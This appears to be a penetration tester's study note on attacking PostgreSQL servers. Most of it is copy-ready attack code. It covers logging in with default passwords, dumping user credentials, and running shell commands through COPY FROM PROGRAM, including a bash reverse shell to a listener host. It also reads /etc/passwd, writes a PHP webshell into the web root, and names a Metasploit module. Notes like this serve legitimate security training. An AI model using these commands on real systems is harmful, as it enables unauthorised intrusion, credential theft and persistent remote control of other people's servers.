---
tags: [service]
---
# 5432 - PostgreSQL

> Like MSSQL, Postgres can run OS commands and read/write files when you have a privileged login.
> Related: [[SQL Injection]] · [[Password Attacks MOC]] · [[1433 - MSSQL]]

## Connect
```bash
nmap -p5432 -sV $IP
psql -h $IP -U postgres -d postgres         # default: postgres / postgres  (or blank)
```
Default creds: `postgres:postgres`, `postgres:<blank>`, app-specific. → [[Service Enumeration Methodology]]

## Enumerate
```sql
\l                      -- list databases
\c dbname               -- connect
\dt                     -- list tables
\du                     -- list roles (who is superuser)
SELECT * FROM users;    -- dump creds
```

## Code execution (superuser)
```sql
-- COPY ... FROM PROGRAM runs shell commands (Postgres 9.3+, superuser):
DROP TABLE IF EXISTS cmd; CREATE TABLE cmd(o text);
COPY cmd FROM PROGRAM 'id';
SELECT * FROM cmd;
COPY cmd FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/LHOST/443 0>&1"';   -- reverse shell
```
- **CVE-2019-9193** exposed this to some non-superusers too.
- Metasploit `exploit/multi/postgres/postgres_copy_from_program_cmd_exec` automates it (mind your one-MSF-use rule).

## File read / write
```sql
CREATE TABLE f(t text); COPY f FROM '/etc/passwd'; SELECT * FROM f;   -- read
COPY (SELECT '<?php system($_GET[c]);?>') TO '/var/www/html/sh.php';  -- write webshell
```

## Pitfalls
- `COPY FROM PROGRAM` needs superuser (or the CVE conditions) — check `\du` first.
- Land as the `postgres` OS user after RCE → then Linux privesc. → [[Linux PrivEsc MOC]]
